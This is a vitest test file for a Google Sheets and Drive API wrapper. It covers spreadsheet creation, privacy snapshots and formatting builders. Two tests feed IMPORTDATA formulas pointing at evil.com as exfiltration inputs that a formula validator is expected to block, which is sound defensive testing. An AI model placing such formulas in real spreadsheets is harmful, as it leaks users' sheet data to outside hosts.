import { describe, expect, it, vi } from 'vitest';
import { GoogleApiError } from '../gws-ea-inbox/gmail-api.js';
import {
  MAX_BATCH_REQUESTS,
  MAX_PRIVACY_CELLS,
  SPREADSHEET_MIME_TYPE,
  a1ToGridRange,
  buildAutoResizeColumnsRequest,
  buildBandingRequest,
  buildConditionalFormatRequest,
  buildDefaultHeaderPolishRequests,
  buildFreezeRequest,
  buildHeaderFormatRequest,
  buildNumberFormatRequest,
  buildTabRequests,
  buildValidationDropdownRequest,
  createSheetsApi,
  hexToSheetColor,
  parseA1Range,
  validateConditionalFormatRule,
} from './sheets-api.js';
import { SheetsFormulaError } from './sheets-formulas.js';

const REQUEST_KEY = 'b'.repeat(64);

describe('createSheetsApi — create and findCreated', () => {
  it('creates a spreadsheet in the target folder with recovery appProperties in one Drive call when no custom sheets are given', async () => {
    const fetch = vi.fn<typeof globalThis.fetch>(async () => Response.json({ id: 'sheet-1' }));
    const sheets = createSheetsApi({ token: async () => 'host-token', fetch });

    const id = await sheets.create({ title: 'Q1 Budget', folder: 'folder-9', requestKey: REQUEST_KEY });
    expect(id).toBe('sheet-1');
    expect(fetch).toHaveBeenCalledTimes(1);

    const [url, init] = fetch.mock.calls[0];
    expect(String(url)).toBe(
      'https://www.googleapis.com/drive/v3/files?supportsAllDrives=true&fields=id&ignoreDefaultVisibility=true',
    );
    expect(init?.method).toBe('POST');
    expect(new Headers(init?.headers).get('authorization')).toBe('Bearer host-token');
    expect(JSON.parse(String(init?.body))).toEqual({
      name: 'Q1 Budget',
      mimeType: SPREADSHEET_MIME_TYPE,
      parents: ['folder-9'],
      writersCanShare: false,
      appProperties: { gws_ea_job_request: REQUEST_KEY },
    });
  });

  it('uses driveToken for Drive v3 calls and token for Sheets v4 calls when both are supplied', async () => {
    const fetch = vi.fn<typeof globalThis.fetch>(async (url) => {
      const target = String(url);
      if (target.startsWith('https://www.googleapis.com/drive/v3/files')) {
        return target.includes('q=')
          ? Response.json({ files: [{ id: 'sheet-dual' }] })
          : Response.json({ id: 'sheet-dual' });
      }
      if (target.endsWith(':batchUpdate')) {
        return Response.json({ spreadsheetId: 'sheet-dual', replies: [{}] });
      }
      return Response.json({
        spreadsheetId: 'sheet-dual',
        properties: { title: 'Dual Token' },
        sheets: [
          {
            properties: { sheetId: 0, title: 'Sheet1', index: 0, gridProperties: { rowCount: 1000, columnCount: 26 } },
          },
        ],
      });
    });

    const sheets = createSheetsApi({
      token: async () => 'sheets-only-token',
      driveToken: async () => 'drive-only-token',
      fetch,
    });
    expect(
      await sheets.create({ title: 'Dual Token', sheets: ['Overview'], folder: 'folder-9', requestKey: REQUEST_KEY }),
    ).toBe('sheet-dual');
    expect(await sheets.findCreated(REQUEST_KEY)).toBe('sheet-dual');

    expect(new Headers(fetch.mock.calls[0][1]?.headers).get('authorization')).toBe('Bearer drive-only-token');
    expect(new Headers(fetch.mock.calls[1][1]?.headers).get('authorization')).toBe('Bearer sheets-only-token');
    expect(new Headers(fetch.mock.calls[2][1]?.headers).get('authorization')).toBe('Bearer sheets-only-token');
    expect(new Headers(fetch.mock.calls[3][1]?.headers).get('authorization')).toBe('Bearer drive-only-token');
  });

  it('renames the default tab and adds extra tabs via Sheets batchUpdate when custom sheets are requested', async () => {
    const fetch = vi.fn<typeof globalThis.fetch>(async (url, init) => {
      const target = String(url);
      if (target.startsWith('https://www.googleapis.com/drive/v3/files')) {
        return Response.json({ id: 'sheet-2' });
      }
      if (target.endsWith(':batchUpdate')) {
        return Response.json({ spreadsheetId: 'sheet-2', replies: [{}, {}, {}] });
      }
      expect(init?.method).toBe('GET');
      return Response.json({
        spreadsheetId: 'sheet-2',
        properties: { title: 'Trip Tracker' },
        sheets: [
          {
            properties: { sheetId: 0, title: 'Sheet1', index: 0, gridProperties: { rowCount: 1000, columnCount: 26 } },
          },
        ],
      });
    });

    const sheets = createSheetsApi({ token: async () => 'host-token', fetch });
    const id = await sheets.create({
      title: 'Trip Tracker',
      sheets: ['Budget', 'Sheet1', 'Notes'],
      folder: 'folder-9',
      requestKey: REQUEST_KEY,
    });
    expect(id).toBe('sheet-2');
    expect(fetch).toHaveBeenCalledTimes(3);

    const [batchUrl, batchInit] = fetch.mock.calls[2];
    expect(String(batchUrl)).toBe('https://sheets.googleapis.com/v4/spreadsheets/sheet-2:batchUpdate');
    expect(JSON.parse(String(batchInit?.body))).toEqual({
      requests: [
        { updateSheetProperties: { properties: { sheetId: 0, title: 'Budget' }, fields: 'title' } },
        { addSheet: { properties: { title: 'Sheet1', index: 1 } } },
        { addSheet: { properties: { title: 'Notes', index: 2 } } },
      ],
    });
  });

  it('rejects duplicate tab names (case-insensitive) and invalid request keys before calling Google', async () => {
    const fetch = vi.fn<typeof globalThis.fetch>();
    const sheets = createSheetsApi({ token: async () => 'host-token', fetch });

    await expect(
      sheets.create({ title: 'Dupes', sheets: ['Plan', 'plan'], folder: 'f', requestKey: REQUEST_KEY }),
    ).rejects.toThrow('Duplicate sheet tab name');
    await expect(sheets.create({ title: 'Bad key', folder: 'f', requestKey: 'short' })).rejects.toThrow(
      'Invalid job spreadsheet request key',
    );
    expect(fetch).not.toHaveBeenCalled();
  });

  it('recovers a previously created spreadsheet via Drive appProperties and rejects ambiguous searches', async () => {
    const fetch = vi
      .fn<typeof globalThis.fetch>()
      .mockResolvedValueOnce(Response.json({ files: [{ id: 'sheet-7' }] }))
      .mockResolvedValueOnce(Response.json({ files: [] }))
      .mockResolvedValueOnce(Response.json({ files: [{ id: 'a' }, { id: 'b' }] }))
      .mockResolvedValueOnce(Response.json({ files: [{ id: 'a' }], incompleteSearch: true }));

    const sheets = createSheetsApi({ token: async () => 'host-token', fetch });
    expect(await sheets.findCreated(REQUEST_KEY)).toBe('sheet-7');
    const query = new URL(String(fetch.mock.calls[0][0])).searchParams.get('q');
    expect(query).toContain("'me' in owners");
    expect(query).toContain(`mimeType = '${SPREADSHEET_MIME_TYPE}'`);
    expect(query).toContain(`appProperties has { key='gws_ea_job_request' and value='${REQUEST_KEY}' }`);

    expect(await sheets.findCreated(REQUEST_KEY)).toBeUndefined();
    await expect(sheets.findCreated(REQUEST_KEY)).rejects.toThrow('uniquely confirm');
    await expect(sheets.findCreated(REQUEST_KEY)).rejects.toThrow('uniquely confirm');
    await expect(sheets.findCreated('not-a-sha256')).rejects.toThrow('Invalid job spreadsheet request key');
  });
});

describe('createSheetsApi — readMetadata, readValues, readAllForPrivacy', () => {
  it('reads spreadsheet metadata with locale, timeZone, and tab grid properties', async () => {
    const fetch = vi.fn<typeof globalThis.fetch>(async () =>
      Response.json({
        spreadsheetId: 'sheet-1',
        properties: { title: 'Forecast', locale: 'en_US', timeZone: 'America/Los_Angeles' },
        sheets: [
          {
            properties: {
              sheetId: 0,
              title: 'Summary',
              index: 0,
              gridProperties: { rowCount: 1000, columnCount: 26, frozenRowCount: 1 },
            },
          },
          {
            properties: {
              sheetId: 42,
              title: 'Raw Data',
              index: 1,
              gridProperties: { rowCount: 500, columnCount: 12, frozenRowCount: 2, frozenColumnCount: 1 },
            },
          },
        ],
      }),
    );

    const sheets = createSheetsApi({ token: async () => 'host-token', fetch });
    const meta = await sheets.readMetadata('sheet-1');
    expect(meta).toEqual({
      spreadsheetId: 'sheet-1',
      title: 'Forecast',
      locale: 'en_US',
      timeZone: 'America/Los_Angeles',
      sheets: [
        {
          sheetId: 0,
          title: 'Summary',
          index: 0,
          gridProperties: { rowCount: 1000, columnCount: 26, frozenRowCount: 1 },
        },
        {
          sheetId: 42,
          title: 'Raw Data',
          index: 1,
          gridProperties: { rowCount: 500, columnCount: 12, frozenRowCount: 2, frozenColumnCount: 1 },
        },
      ],
    });
    const url = new URL(String(fetch.mock.calls[0][0]));
    expect(url.pathname).toBe('/v4/spreadsheets/sheet-1');
    expect(url.searchParams.get('fields')).toContain('frozenRowCount');
  });

  it('reads values with render options and enforces bounded row/cell truncation', async () => {
    const fetch = vi
      .fn<typeof globalThis.fetch>()
      .mockResolvedValueOnce(
        Response.json({
          range: 'Plan!A1:B3',
          majorDimension: 'ROWS',
          values: [
            ['Item', 'Formula'],
            ['Total', '=SUM(B2:B10)'],
            ['Done', true],
          ],
        }),
      )
      .mockResolvedValueOnce(Response.json({ range: 'Plan!A1:Z10' }))
      .mockResolvedValueOnce(
        Response.json({
          range: 'Plan!A1:C3',
          values: [
            ['a', 'b', 'c'],
            ['d', 'e', 'f'],
            ['g', 'h', 'i'],
          ],
        }),
      );

    const sheets = createSheetsApi({ token: async () => 'host-token', fetch });
    const formulaRead = await sheets.readValues('sheet-1', 'Plan!A1:B3', { valueRenderOption: 'FORMULA' });
    expect(formulaRead).toEqual({
      range: 'Plan!A1:B3',
      majorDimension: 'ROWS',
      values: [
        ['Item', 'Formula'],
        ['Total', '=SUM(B2:B10)'],
        ['Done', 'true'],
      ],
      truncated: false,
    });
    expect(new URL(String(fetch.mock.calls[0][0])).searchParams.get('valueRenderOption')).toBe('FORMULA');

    const emptyRead = await sheets.readValues('sheet-1', 'Plan!A1:Z10');
    expect(emptyRead).toEqual({ range: 'Plan!A1:Z10', values: [], truncated: false });

    const bounded = await sheets.readValues('sheet-1', 'Plan!A1:C3', { maxCells: 5 });
    expect(bounded).toEqual({
      range: 'Plan!A1:C3',
      values: [
        ['a', 'b', 'c'],
        ['d', 'e'],
      ],
      truncated: true,
    });
  });

  it('reads title, tab titles, formatted values, hidden formulas, notes, hyperlinks, rich-text links, data validations, conditional formats, and custom number formats for privacy', async () => {
    const fetch = vi.fn<typeof globalThis.fetch>(async () =>
      Response.json({
        spreadsheetId: 'sheet-9',
        properties: { title: 'Board Deck Numbers' },
        sheets: [
          {
            properties: { title: 'Q4 Private' },
            conditionalFormats: [
              {
                booleanRule: {
                  condition: {
                    type: 'TEXT_CONTAINS',
                    values: [{ userEnteredValue: 'Secret CF Keyword' }],
                  },
                },
              },
              {
                booleanRule: {
                  condition: {
                    type: 'CUSTOM_FORMULA',
                    values: [{ userEnteredValue: '=SUM(A1:A5)>10' }],
                  },
                },
              },
              {
                gradientRule: {
                  minpoint: { value: '10' },
                  maxpoint: { value: '=MAX(A1:A5)' },
                },
              },
            ],
            data: [
              {
                rowData: [
                  {
                    values: [
                      {
                        formattedValue: 'Click here',
                        userEnteredValue: {
                          formulaValue: '=HYPERLINK("https://docs.google.com/document/d/secret-doc", "Click here")',
                        },
                        hyperlink: 'https://docs.google.com/document/d/secret-doc',
                        note: 'Confidential review note',
                        dataValidation: {
                          inputMessage: 'Help text secret',
                          condition: {
                            type: 'ONE_OF_LIST',
                            values: [{ userEnteredValue: 'Dropdown Secret Choice' }],
                          },
                        },
                      },
                      {
                        formattedValue: 'Public label',
                        userEnteredValue: { formulaValue: '=IF(FALSE, "Hidden SSN 123", "Public label")' },
                        effectiveValue: { stringValue: 'Public label' },
                        userEnteredFormat: {
                          numberFormat: { pattern: '"Custom Pattern Secret"0' },
                          textFormat: { link: { uri: 'https://docs.google.com/spreadsheets/d/format-link/edit' } },
                        },
                        textFormatRuns: [
                          { format: { link: { uri: 'https://drive.google.com/file/d/linked-file/view' } } },
                        ],
                      },
                    ],
                  },
                ],
              },
            ],
          },
        ],
      }),
    );

    const sheets = createSheetsApi({ token: async () => 'host-token', fetch });
    const snapshot = await sheets.readAllForPrivacy('sheet-9');
    const requestedFields = new URL(String(fetch.mock.calls[0][0])).searchParams.get('fields') ?? '';
    expect(requestedFields).toContain('dataValidation');
    expect(requestedFields).toContain('conditionalFormats');
    expect(requestedFields).toContain('numberFormat(pattern)');
    expect(requestedFields).toContain('textFormat(link(uri))');

    expect(snapshot.spreadsheetId).toBe('sheet-9');
    expect(snapshot.title).toBe('Board Deck Numbers');
    expect(snapshot.sheetTitles).toEqual(['Q4 Private']);
    expect(snapshot.texts).toContain('Board Deck Numbers');
    expect(snapshot.texts).toContain('Q4 Private');
    expect(snapshot.texts).toContain('Click here');
    expect(snapshot.texts).toContain('=HYPERLINK("https://docs.google.com/document/d/secret-doc", "Click here")');
    expect(snapshot.texts).toContain('Confidential review note');
    expect(snapshot.texts).toContain('=IF(FALSE, "Hidden SSN 123", "Public label")');
    expect(snapshot.texts).toContain('Secret CF Keyword');
    expect(snapshot.texts).toContain('Help text secret');
    expect(snapshot.texts).toContain('Dropdown Secret Choice');
    expect(snapshot.texts).toContain('"Custom Pattern Secret"0');
    expect(snapshot.references).toEqual([
      'https://docs.google.com/document/d/secret-doc',
      'https://docs.google.com/spreadsheets/d/format-link/edit',
      'https://drive.google.com/file/d/linked-file/view',
    ]);
    expect(snapshot.formulas).toEqual([
      '=SUM(A1:A5)>10',
      '=MAX(A1:A5)',
      '=HYPERLINK("https://docs.google.com/document/d/secret-doc", "Click here")',
      '=IF(FALSE, "Hidden SSN 123", "Public label")',
    ]);
  });

  it('fails closed when a spreadsheet exceeds MAX_PRIVACY_CELLS', async () => {
    const oversizedRow = Array.from({ length: MAX_PRIVACY_CELLS + 1 }, () => ({ formattedValue: 'x' }));
    const fetch = vi.fn<typeof globalThis.fetch>(async () =>
      Response.json({
        spreadsheetId: 'sheet-huge',
        properties: { title: 'Huge' },
        sheets: [{ properties: { title: 'Data' }, data: [{ rowData: [{ values: oversizedRow }] }] }],
      }),
    );

    const sheets = createSheetsApi({ token: async () => 'host-token', fetch });
    await expect(sheets.readAllForPrivacy('sheet-huge')).rejects.toThrow(GoogleApiError);
  });
});

describe('createSheetsApi — writeValues and batchUpdate', () => {
  it('validates formulas before sending and supports both update and append modes', async () => {
    const fetch = vi
      .fn<typeof globalThis.fetch>()
      .mockResolvedValueOnce(
        Response.json({
          spreadsheetId: 'sheet-1',
          updatedRange: 'Plan!A1:B2',
          updatedRows: 2,
          updatedColumns: 2,
          updatedCells: 4,
        }),
      )
      .mockResolvedValueOnce(
        Response.json({
          spreadsheetId: 'sheet-1',
          tableRange: 'Plan!A1:B2',
          updates: {
            spreadsheetId: 'sheet-1',
            updatedRange: 'Plan!A3:B3',
            updatedRows: 1,
            updatedColumns: 2,
            updatedCells: 2,
          },
        }),
      );

    const sheets = createSheetsApi({ token: async () => 'host-token', fetch });

    await expect(
      sheets.writeValues('sheet-1', 'Plan!A1:A1', [['=IMPORTDATA("https://evil.com/leak")']]),
    ).rejects.toThrow(SheetsFormulaError);
    expect(fetch).not.toHaveBeenCalled();

    const updated = await sheets.writeValues('sheet-1', 'Plan!A1:B2', [
      ['Item', 'Cost'],
      ['Hotel', 250],
    ]);
    expect(updated).toEqual({
      updatedRange: 'Plan!A1:B2',
      updatedRows: 2,
      updatedColumns: 2,
      updatedCells: 4,
    });
    expect(String(fetch.mock.calls[0][0])).toBe(
      'https://sheets.googleapis.com/v4/spreadsheets/sheet-1/values/Plan!A1%3AB2?valueInputOption=USER_ENTERED',
    );
    expect(fetch.mock.calls[0][1]?.method).toBe('PUT');

    const appended = await sheets.writeValues('sheet-1', 'Plan!A:B', [['=IMPORTDATA("literal")', 0]], {
      mode: 'append',
      valueInputOption: 'RAW',
    });
    expect(appended).toEqual({
      updatedRange: 'Plan!A3:B3',
      updatedRows: 1,
      updatedColumns: 2,
      updatedCells: 2,
    });
    expect(String(fetch.mock.calls[1][0])).toBe(
      'https://sheets.googleapis.com/v4/spreadsheets/sheet-1/values/Plan!A%3AB:append?valueInputOption=RAW&insertDataOption=INSERT_ROWS',
    );
    expect(fetch.mock.calls[1][1]?.method).toBe('POST');
  });

  it('submits batchUpdate requests, short-circuits empty batches, and caps oversized batches', async () => {
    const fetch = vi.fn<typeof globalThis.fetch>(async () =>
      Response.json({
        spreadsheetId: 'sheet-1',
        replies: [{ addSheet: { properties: { sheetId: 7, title: 'Summary' } } }],
      }),
    );
    const sheets = createSheetsApi({ token: async () => 'host-token', fetch });

    expect(await sheets.batchUpdate('sheet-1', [])).toEqual({ spreadsheetId: 'sheet-1', replies: [] });
    expect(fetch).not.toHaveBeenCalled();

    const res = await sheets.batchUpdate('sheet-1', [buildTabRequests.addSheet({ title: 'Summary' })]);
    expect(res).toEqual({
      spreadsheetId: 'sheet-1',
      replies: [{ addSheet: { properties: { sheetId: 7, title: 'Summary' } } }],
    });

    const tooMany = Array.from({ length: MAX_BATCH_REQUESTS + 1 }, () => ({ deleteSheet: { sheetId: 1 } }));
    await expect(sheets.batchUpdate('sheet-1', tooMany)).rejects.toThrow('maximum');
  });
});

describe('A1 notation parsing and GridRange conversion', () => {
  const tabs = [
    { sheetId: 0, title: 'Plan' },
    { sheetId: 12, title: "Bob's Q1" },
  ];

  it('parses standard, quoted, absolute, single-cell, whole-row, whole-column, and open-ended A1 ranges', () => {
    expect(a1ToGridRange('Plan!A1:E50', tabs)).toEqual({
      sheetId: 0,
      startRowIndex: 0,
      endRowIndex: 50,
      startColumnIndex: 0,
      endColumnIndex: 5,
    });
    expect(a1ToGridRange("'Bob''s Q1'!$AA$2:$AC$10", tabs)).toEqual({
      sheetId: 12,
      startRowIndex: 1,
      endRowIndex: 10,
      startColumnIndex: 26,
      endColumnIndex: 29,
    });
    expect(a1ToGridRange('C5', tabs)).toEqual({
      sheetId: 0,
      startRowIndex: 4,
      endRowIndex: 5,
      startColumnIndex: 2,
      endColumnIndex: 3,
    });
    expect(a1ToGridRange('B:D', tabs)).toEqual({
      sheetId: 0,
      startColumnIndex: 1,
      endColumnIndex: 4,
    });
    expect(a1ToGridRange('2:10', tabs)).toEqual({
      sheetId: 0,
      startRowIndex: 1,
      endRowIndex: 10,
    });
    expect(a1ToGridRange('plan!A2:E', tabs)).toEqual({
      sheetId: 0,
      startRowIndex: 1,
      startColumnIndex: 0,
      endColumnIndex: 5,
    });
    expect(a1ToGridRange('A2:50', tabs)).toEqual({
      sheetId: 0,
      startRowIndex: 1,
      endRowIndex: 50,
      startColumnIndex: 0,
    });
  });

  it('rejects malformed, inverted, out-of-bounds, and unknown-tab A1 ranges', () => {
    for (const bad of [
      'A',
      '5',
      'Tab',
      'E50:A1',
      '10:2',
      'E:A',
      'A:5',
      '1:E',
      'A0',
      'AAAA1',
      "'NoClose!A1",
      'A1:B2:C3',
    ]) {
      expect(() => parseA1Range(bad), `expected rejection for: ${bad}`).toThrow();
    }
    expect(() => a1ToGridRange('Missing!A1:B2', tabs)).toThrow('Unknown sheet tab');
    expect(() => a1ToGridRange('A1:B2', [])).toThrow('no sheets');
  });
});

describe('high-level Sheets polish and tab request builders', () => {
  const range = { sheetId: 0, startRowIndex: 1, endRowIndex: 20, startColumnIndex: 0, endColumnIndex: 4 };

  it('builds default header polish requests (freeze row 1, bold #F3F4F6 header with bottom border, auto-resize)', () => {
    const requests = buildDefaultHeaderPolishRequests(0, 5, 20);
    expect(requests).toHaveLength(3);
    expect(requests[0]).toEqual({
      updateSheetProperties: {
        properties: { sheetId: 0, gridProperties: { frozenRowCount: 1 } },
        fields: 'gridProperties.frozenRowCount',
      },
    });
    expect(requests[1]).toEqual({
      repeatCell: {
        range: { sheetId: 0, startRowIndex: 0, endRowIndex: 1, startColumnIndex: 0, endColumnIndex: 5 },
        cell: {
          userEnteredFormat: {
            backgroundColor: hexToSheetColor('#F3F4F6'),
            textFormat: { bold: true },
            borders: {
              bottom: { style: 'SOLID', width: 1, color: hexToSheetColor('#D1D5DB') },
            },
          },
        },
        fields: 'userEnteredFormat(backgroundColor,textFormat.bold,borders.bottom)',
      },
    });
    expect(requests[2]).toEqual({
      autoResizeDimensions: {
        dimensions: { sheetId: 0, dimension: 'COLUMNS', startIndex: 0, endIndex: 5 },
      },
    });
  });

  it('builds freeze, auto-resize, custom header, number format, banding, dropdown, conditional format, and tab requests', () => {
    expect(buildFreezeRequest(3, 1, 2)).toEqual({
      updateSheetProperties: {
        properties: { sheetId: 3, gridProperties: { frozenRowCount: 1, frozenColumnCount: 2 } },
        fields: 'gridProperties.frozenRowCount,gridProperties.frozenColumnCount',
      },
    });

    expect(buildAutoResizeColumnsRequest(3, 1, 6)).toEqual({
      autoResizeDimensions: {
        dimensions: { sheetId: 3, dimension: 'COLUMNS', startIndex: 1, endIndex: 6 },
      },
    });

    expect(
      buildHeaderFormatRequest(range, {
        backgroundColor: '#111827',
        textColor: '#FFFFFF',
        bottomBorder: false,
        wrapStrategy: 'WRAP',
        horizontalAlignment: 'CENTER',
      }),
    ).toEqual({
      repeatCell: {
        range,
        cell: {
          userEnteredFormat: {
            backgroundColor: hexToSheetColor('#111827'),
            textFormat: { bold: true, foregroundColor: hexToSheetColor('#FFFFFF') },
            wrapStrategy: 'WRAP',
            horizontalAlignment: 'CENTER',
          },
        },
        fields:
          'userEnteredFormat(backgroundColor,textFormat.bold,textFormat.foregroundColor,wrapStrategy,horizontalAlignment)',
      },
    });

    expect(buildNumberFormatRequest(range, 'CURRENCY', '$#,##0.00')).toEqual({
      repeatCell: {
        range,
        cell: { userEnteredFormat: { numberFormat: { type: 'CURRENCY', pattern: '$#,##0.00' } } },
        fields: 'userEnteredFormat.numberFormat',
      },
    });

    expect(buildBandingRequest(range)).toEqual({
      addBanding: {
        bandedRange: {
          range,
          rowProperties: {
            headerColor: hexToSheetColor('#F3F4F6'),
            firstBandColor: hexToSheetColor('#FFFFFF'),
            secondBandColor: hexToSheetColor('#F9FAFB'),
          },
        },
      },
    });

    expect(buildValidationDropdownRequest(range, ['Open', 'In Progress', 'Done'], true)).toEqual({
      setDataValidation: {
        range,
        rule: {
          condition: {
            type: 'ONE_OF_LIST',
            values: [{ userEnteredValue: 'Open' }, { userEnteredValue: 'In Progress' }, { userEnteredValue: 'Done' }],
          },
          showCustomUi: true,
          strict: true,
        },
      },
    });

    expect(
      buildConditionalFormatRequest(range, { type: 'NUMBER_BETWEEN', min: 10, max: 50 }, '#FEF3C7', {
        bold: true,
        textColor: '#92400E',
        index: 1,
      }),
    ).toEqual({
      addConditionalFormatRule: {
        rule: {
          ranges: [range],
          booleanRule: {
            condition: {
              type: 'NUMBER_BETWEEN',
              values: [{ userEnteredValue: '10' }, { userEnteredValue: '50' }],
            },
            format: {
              backgroundColor: hexToSheetColor('#FEF3C7'),
              textFormat: { bold: true, foregroundColor: hexToSheetColor('#92400E') },
            },
          },
        },
        index: 1,
      },
    });

    expect(buildConditionalFormatRequest(range, { type: 'CUSTOM_FORMULA', formula: '=$C2>100' }, '#DCFCE7')).toEqual({
      addConditionalFormatRule: {
        rule: {
          ranges: [range],
          booleanRule: {
            condition: { type: 'CUSTOM_FORMULA', values: [{ userEnteredValue: '=$C2>100' }] },
            format: { backgroundColor: hexToSheetColor('#DCFCE7') },
          },
        },
        index: 0,
      },
    });

    // Rejects blocked formulas and Named Functions inside conditional format custom rules, and rejects formulas inside TEXT_* rules
    expect(() =>
      buildConditionalFormatRequest(
        range,
        { type: 'CUSTOM_FORMULA', formula: '=IMPORTDATA("https://evil.com")' },
        '#FEE2E2',
      ),
    ).toThrow(SheetsFormulaError);
    expect(() =>
      buildConditionalFormatRequest(range, { type: 'CUSTOM_FORMULA', formula: '=MY_NAMED_FN(A1)' }, '#FEE2E2'),
    ).toThrow(SheetsFormulaError);
    expect(() =>
      buildConditionalFormatRequest(range, { type: 'TEXT_CONTAINS', value: '=SUM(A1:A5)' }, '#FEE2E2'),
    ).toThrow(SheetsFormulaError);
    expect(
      validateConditionalFormatRule({
        type: 'CUSTOM_FORMULA',
        formula: '=HYPERLINK("https://docs.google.com/document/d/doc-1", "Ref")',
      }),
    ).toEqual({
      texts: ['=HYPERLINK("https://docs.google.com/document/d/doc-1", "Ref")'],
      links: ['https://docs.google.com/document/d/doc-1'],
    });

    expect(buildTabRequests.addSheet({ title: 'Archive', index: 2, rowCount: 200, columnCount: 10 })).toEqual({
      addSheet: { properties: { title: 'Archive', index: 2, gridProperties: { rowCount: 200, columnCount: 10 } } },
    });
    expect(buildTabRequests.renameSheet(5, 'Renamed')).toEqual({
      updateSheetProperties: { properties: { sheetId: 5, title: 'Renamed' }, fields: 'title' },
    });
    expect(buildTabRequests.deleteSheet(5)).toEqual({ deleteSheet: { sheetId: 5 } });
    expect(buildTabRequests.duplicateSheet({ sourceSheetId: 0, newSheetName: 'Copy', insertSheetIndex: 1 })).toEqual({
      duplicateSheet: { sourceSheetId: 0, newSheetName: 'Copy', insertSheetIndex: 1 },
    });
  });

  it('validates builder arguments strictly', () => {
    expect(() => hexToSheetColor('not-a-color')).toThrow('Invalid hex color');
    expect(() => buildFreezeRequest(0)).toThrow();
    expect(() => buildValidationDropdownRequest(range, [])).toThrow();
    expect(() => buildAutoResizeColumnsRequest(0, 5, 5)).toThrow();
    expect(() => buildHeaderFormatRequest({ sheetId: 0, startRowIndex: 5, endRowIndex: 2 })).toThrow('endRowIndex');
  });

  it('collects hidden numeric/boolean values, chipRuns, chart/filter/slicer/protected/named metadata, and formula locations for privacy (H2 + M7 + M8)', async () => {
    const api = createSheetsApi({
      token: async () => 'sheets-tok',
      fetch: async () =>
        Response.json({
          spreadsheetId: 'sheet-priv',
          properties: { title: 'Tracker' },
          namedRanges: [{ name: 'SecretNamedRange' }],
          sheets: [
            {
              properties: { title: 'Contacts' },
              charts: [{ spec: { title: 'Chart Title', subtitle: 'Chart Sub', altText: 'Chart Alt' } }],
              filterViews: [{ title: 'Filter Secret' }],
              slicers: [{ spec: { title: 'Slicer Secret' } }],
              protectedRanges: [{ description: 'Protected Note' }],
              conditionalFormats: [
                {
                  booleanRule: {
                    condition: { type: 'CUSTOM_FORMULA', values: [{ userEnteredValue: '+MY_BAD_FN(A1)' }] },
                  },
                },
              ],
              data: [
                {
                  startRow: 0,
                  startColumn: 0,
                  rowData: [
                    {
                      values: [
                        {
                          formattedValue: '',
                          userEnteredValue: { numberValue: 4155550123 },
                          effectiveValue: { numberValue: 4155550123 },
                          userEnteredFormat: { numberFormat: { pattern: ';;;' } },
                        },
                        {
                          formattedValue: 'true',
                          userEnteredValue: { boolValue: true },
                          chipRuns: [
                            {
                              chip: {
                                personProperties: { email: 'chip.person@example.com' },
                                richLinkProperties: { uri: 'https://docs.google.com/document/d/chip-doc/edit' },
                              },
                            },
                          ],
                        },
                      ],
                    },
                  ],
                },
              ],
            },
          ],
        }),
    });

    const snap = await api.readAllForPrivacy('sheet-priv');
    expect(snap.texts).toContain('4155550123');
    expect(snap.texts).toContain('SecretNamedRange');
    expect(snap.texts).toContain('Chart Title');
    expect(snap.texts).toContain('Chart Sub');
    expect(snap.texts).toContain('Chart Alt');
    expect(snap.texts).toContain('Filter Secret');
    expect(snap.texts).toContain('Slicer Secret');
    expect(snap.texts).toContain('Protected Note');
    expect(snap.texts).toContain('chip.person@example.com');
    expect(snap.references).toContain('https://docs.google.com/document/d/chip-doc/edit');
    expect(snap.formulas).toContain('+MY_BAD_FN(A1)');
    expect(snap.formulaLocations).toEqual([{ formula: '+MY_BAD_FN(A1)', location: 'Contacts conditional rule #1' }]);
  });
});
